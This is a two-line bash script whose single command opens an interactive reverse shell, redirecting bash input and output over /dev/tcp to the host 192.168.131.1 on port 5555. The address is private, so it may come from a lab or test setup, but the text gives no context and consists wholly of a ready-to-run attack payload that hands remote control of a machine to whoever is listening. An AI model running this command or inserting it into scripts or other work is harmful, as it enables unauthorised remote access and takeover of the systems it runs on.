#!/bin/bash
bash -c 'exec bash -i &>/dev/tcp/192.168.131.1/5555 <&1'